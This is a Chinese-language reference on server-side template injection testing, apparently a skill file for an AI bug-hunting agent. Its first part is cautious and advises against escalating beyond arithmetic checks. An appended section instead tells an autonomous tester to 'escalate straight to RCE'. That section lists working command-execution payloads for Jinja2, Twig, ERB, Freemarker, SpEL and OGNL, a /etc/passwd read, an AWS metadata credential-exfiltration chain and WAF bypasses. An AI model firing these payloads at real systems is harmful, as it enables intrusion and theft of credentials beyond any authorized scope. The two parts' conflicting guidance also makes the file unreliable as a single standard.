# 模板与表达式验证参考

## 默认算术对照

1. 普通随机文本确认输入位置与原始响应。
2. 按技术线索选择一种表达式，例如 `{{7*7}}`、`${7*7}` 或 `<%= 7*7 %>`；不把某种语法当作所有引擎通用语法。
3. 改成另一算式，例如 `8*8`，核对结果确实随表达式变化。
4. 在原始 HTTP 正文或服务器生成文件中检查，区分浏览器 JS、客户端模板、预览器和真正的服务端计算。
5. 对照缓存、异步生成、错误页与普通反射，保留正常/变体请求响应。

直接提交 `49` 再看到 `49` 仅说明反射。页面本就包含 49、WAF 错误页含算式或浏览器执行模板都不足以确认 SSTI。

## 引擎与版本

| 线索 | 可以缩小的范围 | 局限 |
|---|---|---|
| `{{...}}` 算术 | Jinja2、Twig、Nunjucks、Pebble 等可能 | 单一输出不能唯一识别引擎 |
| `${...}` 算术 | FreeMarker、部分 EL、Mako 等可能 | Velocity/Thymeleaf 等不保证接受同一表达式 |
| `<%=...%>` | ERB/EJS 相应上下文 | 不同引擎和转义模式不同 |
| 字符串乘法差异 | 部分版本 Jinja2/Twig 的辅助线索 | 类型转换、配置或版本变化可使推断失效 |
| 错误类/堆栈 | 组件与调用路径线索 | 可被包装、伪造或缓存，不单独证明输入已执行 |

结合实际组件、版本和上下文保留“可能”范围。不要通过 Java Runtime、配置转储或枚举对象类树做默认指纹识别，它们可能读取秘密或触发更高影响动作。

## 执行层级与预期边界

确认服务端表达式求值后，仍需判断功能是否本就允许用户编写模板。预期内的受限模板算术不是自动成立的漏洞；需要证明用户输入被当作不应解释的模板代码，或越过实际授权/沙箱边界。

表达式执行、环境读取、任意文件读取、出网与 RCE 分层取证。旧教程中硬编码 `__subclasses__()` 索引依赖 Python 版本和进程类加载状态；某些 Twig 或 FreeMarker 执行链也取决于特定历史版本、对象暴露与配置，不能作为通用载荷。

需要进一步验证时先确认相应动作许可及隔离对象，再按实际组件官方文档选最小测试；不把算术成功直接升级为 RCE，不转储 config、环境或用户数据。

## 修复方向

避免将不受信任输入拼接进模板源码，将其作为数据参数传递。合法自定义模板功能还需能力约束、最小对象暴露和经过验证的隔离；单个字符过滤或 WAF 不能替代边界设计。

## 依据与关联

- [PortSwigger：Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [Jinja Sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/)
- [FreeMarker：模板语言安全](https://freemarker.apache.org/docs/app_faq.html#faq_template_uploading_security)
- [命令注入](../hunt-command-injection/SKILL.md)
- [SSRF](../hunt-ssrf/SKILL.md)

<!-- supplementary-reference:start -->

---

## 补充参考资料

> 改编自 [elementalsouls/Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter/tree/f2fbee552cee50e7154e843220fed447db42cd98)，按 CC BY 4.0 提供；许可与署名见 `licenses/Claude-BugHunter-CC-BY-4.0.txt` 与 `licenses/Claude-BugHunter-NOTICE.txt`。本节经过标题与引用适配，不表示原作者认可本项目。

### 来源 SKILL.md 正文

### Autonomous Testing Priority

**Escalate straight to RCE — don't stop at arithmetic detection.**

Arithmetic probes (`{{7*7}}→49`) confirm the injection point but are not proof of impact. The real goal is OS command execution. Arithmetic detection also fails silently when the app echoes the input back (e.g. inside an HTML attribute like `<input value="{{7*7}}">`), producing a false negative even when injection exists.

**Order of attack:**
1. **Try Jinja2 RCE first** (covers Python/Flask — the most common stack in modern web apps):
   ```
   {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
2. **If the endpoint is a traditional web form**, send as form-encoded body — NOT JSON:
   ```
   Content-Type: application/x-www-form-urlencoded
   field={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
   JSON bodies are silently ignored by form-processing endpoints (`request.form['field']` sees nothing).
3. **If Jinja2 fails**, try Twig (PHP/Symfony): `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
4. **Fall back to arithmetic detection** only to fingerprint the engine when RCE payloads fail.

**Proof:** Command output (`uid=N(user) gid=...`) in the response confirms RCE. If the output appears in HTML (inside a `<div>` or `<pre>`), that still counts — the format is irrelevant, the content is the evidence.

---

### 14. SSTI — SERVER-SIDE TEMPLATE INJECTION
> Easy to detect, high payout ($2K–$8K). Direct path to RCE.

#### Detection Payloads (try all)
```
{{7*7}}          → 49 = Jinja2 / Twig
${7*7}           → 49 = Freemarker / Velocity / Mako (all use ${...})
<%= 7*7 %>       → 49 = ERB (Ruby)
*{7*7}           → 49 = Spring Thymeleaf
{{7*'7'}}        → 7777777 = Jinja2 (Python string repetition); 49 = Twig (numeric coercion of '7'). Differentiates Jinja2 from Twig.
```

#### RCE Payloads

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Twig (PHP/Symfony):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**ERB (Ruby):**
```ruby
<%= `id` %>
```

#### Length-constrained injection fields (profile name, display name, subject)
When the injectable field caps input length (a profile-name / display-name field is often ≤30-64 chars), the full `os.popen` one-liner won't fit — but detection and class-enumeration still do. Confirm with the short probe, then enumerate the gadget index in stages instead of one payload:
```python
{{ '7'*7 }}                                  # detection, fits anywhere
{{ [].__class__.__base__.__subclasses__() }} # dump class list, pick the index for subprocess.Popen/os
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate() }}
```
The reflected sink is frequently an **outbound email** (the account-update / confirmation mail rendering your name), not the web page — read the email body for the evaluated output. Disclosed: reports/125980 (profile-name → Jinja2 → confirmation email, length-limited).

#### Where to Test
```
Name/bio/description fields, email templates, invoice name, PDF generators,
URL path parameters, search queries reflected in results, HTTP headers reflected
```

#### CMS / "documentation" template-editor forms (authenticated)

Some SSTI lives behind a logged-in template editor (CMS "edit template" / product-template / email-template
preview). PortSwigger's *"SSTI using documentation"* class is this shape. Three things break a naive attempt:

1. **Fingerprint BEFORE firing RCE — the engine decides the syntax.** Do NOT assume Jinja2. Probe the
   whole matrix and read which one evaluates:
   ```
   ${7*7}  → 49  AND  #{7*7} → 49   ⇒ Freemarker (Java)   ← {{7*7}} does NOTHING here
   {{7*7}} → 49                      ⇒ Jinja2 / Twig
   <%= 7*7 %> → 49                   ⇒ ERB (Ruby)
   *{7*7}  → 49                      ⇒ Thymeleaf (Spring)
   ```
   If `{{7*7}}` renders literally but `${7*7}`→49, you are on **Freemarker** — stop sending `{{config...}}`.

2. **The record id is usually a QUERY param, not a body field.** The editor form posts back to
   `POST /…/template?productId=N` with the id in the URL. The BODY carries only
   `csrf`, `template`, and a `template-action` (`preview` | `save`). Putting the id in the body returns
   `400 "Missing product id"`. So keep the id in the query string (`?productId=N`) AND send a
   form-encoded body of `csrf=…&template=<PAYLOAD>&template-action=preview`.

3. **Re-fetch the CSRF each time and use `preview` to iterate.** GET the editor page to read a *fresh*
   `csrf` hidden field; `template-action=preview` renders your payload WITHOUT persisting (fast feedback
   loop). Switch to `template-action=save` only once the payload is right, then trigger the render
   (load the public page that uses the template) to fire the command.

   **Freemarker documentation RCE** (the documented `Execute` utility — this IS the intended technique):
   ```
   <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
   ```
   Velocity equivalent: `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`.

---

### Related Skills & Chains

- **`hunt-rce`** — SSTI is the easiest path to RCE on Python/Ruby/PHP/Java stacks because the template language already exposes the runtime. Chain primitive: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` or Freemarker `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` → unauthenticated RCE as the rendering worker. Always escalate fingerprint → class-walker → cmd exec.
- **`hunt-xss`** — When the template engine sandboxes the runtime (or you only get the rendered output back as HTML), the same `{{7*7}}` reflection often still yields stored XSS. Chain primitive: sandboxed Jinja2 SSTI without escapes → inject `<script>` into rendered email template → stored XSS hitting every recipient who views the message.
- **`hunt-ssrf`** — Template engines often expose URL fetchers/filters before they expose the runtime, giving you SSRF before RCE. Chain primitive: Twig `{{ include('http://169.254.169.254/latest/meta-data/iam/security-credentials/') }}` or Jinja2 with `url_for`/custom filters → AWS metadata exfil → cloud creds.
- **`hunt-file-upload`** — Office docs, SVGs, and email templates uploaded by the user are common SSTI surfaces (the server re-renders them). Chain primitive: upload a DOCX whose `word/document.xml` contains `${T(java.lang.Runtime).getRuntime().exec("id")}` to a Velocity/Freemarker-driven mail-merge → RCE.
- **`security-arsenal`** — Reach for the engine-specific escape payload tree: Jinja2 class-walker variants (`__subclasses__()[N]` index hunting), Twig `_self.env` registerUndefinedFilterCallback, Freemarker `?new()` Execute, ERB backticks, Velocity `$class.inspect`, Smarty `{php}...{/php}`, plus the WAF-bypass variants (`{{request|attr('application')|...}}`, Unicode escapes, `{%print(...)%}`).
- **`triage-validation`** — Apply the Pre-Severity Gate before claiming Critical RCE. A `{{7*7}} → 49` reflection inside a sandboxed engine (e.g., Twig sandbox mode, Jinja2 SandboxedEnvironment with no escape) is Medium SSTI, not Critical RCE. Prove `id`/OOB DNS callback with a unique marker before writing the report.

### 来源 reference.md 正文

各引擎 payload 与识别方法参考。来源宿主另附深度 payload 文档，未随本仓库分发。

### 引擎判活决策树

```
输入 ${7*7} → 回显 49？
  ├── 是 → Java 系 (Freemarker/Velocity/EL/SpEL/OGNL) 或 Mako
  │   ├── ${class.getClass()} 有响应？ → Freemarker
  │   ├── T(java.lang.Math).random() 有响应？ → SpEL
  │   ├── #request.getClass() 有响应？ → OGNL
  │   └── 以上都不行 → EL 或 Velocity
  └── 否 → 试 {{7*7}}
      ├── 回显 49 → Jinja2 / Twig / Nunjucks / Pebble
      │   ├── {{7*'7'}} → '7777777'？ → Jinja2
      │   ├── {{7*'7'}} → 49？ → Twig
      │   └── {{_self}} → 对象？ → Twig
      └── 否 → 试 <%= 7*7 %>
          ├── 回显 49 → ERB / EJS
          └── 否 → 试 {7*7} → Smarty
```

### 各引擎 RCE payload 速查

#### Jinja2 (Python)

```python
# 读文件
{{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}
# 命令执行
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
# 通过 cycler
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

#### Freemarker (Java)

```
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
```

#### SpEL (Spring)

```
${T(java.lang.Runtime).getRuntime().exec("id")}
#{T(java.lang.Runtime).getRuntime().exec("id")}
```

#### OGNL (Struts2)

```
${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("id")}
%{(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())}
```

#### Twig (PHP)

```php
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

#### ERB (Ruby)

```ruby
<%= system("id") %>
<%= `id` %>
```

### WAF 绕过思路

| 被拦 | 绕过 |
|------|------|
| `{{` | `{%` / `{% print %}` / `{% set x = 7*7 %}{{x}}` |
| `__class__` | `\x5f\x5fclass\x5f\x5f` / `attr('__class__')` |
| `os.popen` | `__import__('os')` → `attr` 链 |
| `Runtime` | 反射 `Class.forName("java.lang.Ru"+"ntime")` |

### 链接

- 深度 payload：来源宿主私有文档，未随本仓库分发
- 命令注入联动：`hunt-command-injection/SKILL.md`
- SSRF 联动：`hunt-ssrf/SKILL.md`

<!-- supplementary-reference:end -->
